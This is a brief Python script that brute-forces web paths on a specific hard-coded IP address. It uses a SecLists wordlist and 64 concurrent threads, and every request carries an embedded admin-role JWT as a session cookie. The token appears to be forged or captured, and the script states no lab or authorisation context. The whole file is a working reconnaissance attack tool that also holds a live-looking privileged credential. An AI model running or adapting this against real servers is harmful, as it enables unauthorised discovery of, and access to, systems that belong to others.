import concurrent.futures, urllib.request, urllib.error, sys, time
B = "http://20.207.193.56:8796"
ADMIN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImRlZmF1bHQifQ.eyJlbWFpbCI6ImFnZW50NzJAZXhhbXBsZS5jb20iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3OTgzMTUwNzEsImFkbV9zaWciOiIzMTRjYjI0ZDg0ODcxMzYzODY1YWY2MjMyYTFlZjNjNDEyMjAwOTU5MDVjY2FkMjU2ZTM4YjM2MTQwMTAyOTg5In0.aVBoHB4hdPCUckeO8mstc-U3DcgYIs-9cYw9El-Zzms"
words=[]
for line in open('/home/thinh/SecLists/Discovery/Web-Content/raft-small-words.txt', errors='ignore'):
    w=line.strip()
    if w and not w.startswith('#') and w not in ('.','..'): words.append(w)
prefixes=["/","/api/","/api/v1/"]
paths=sorted({p+w for p in prefixes for w in words})
print("total",len(paths),flush=True)
def get(path):
    req=urllib.request.Request(B+path, headers={"Cookie": f"ct_session={ADMIN}"})
    try:
        with urllib.request.urlopen(req, timeout=6) as r: return path, r.status, len(r.read())
    except urllib.error.HTTPError as e: return path, e.code, e.headers.get('Content-Length')
    except Exception as e: return path, -1, str(e)[:40]
t=time.time(); hits=0
with concurrent.futures.ThreadPoolExecutor(max_workers=64) as ex:
    for path,st,ln in ex.map(get, paths, chunksize=32):
        if st not in (404,):
            hits+=1
            print("HIT",st,ln,path,flush=True)
print("DONE hits",hits,"in",round(time.time()-t,1),"s",flush=True)
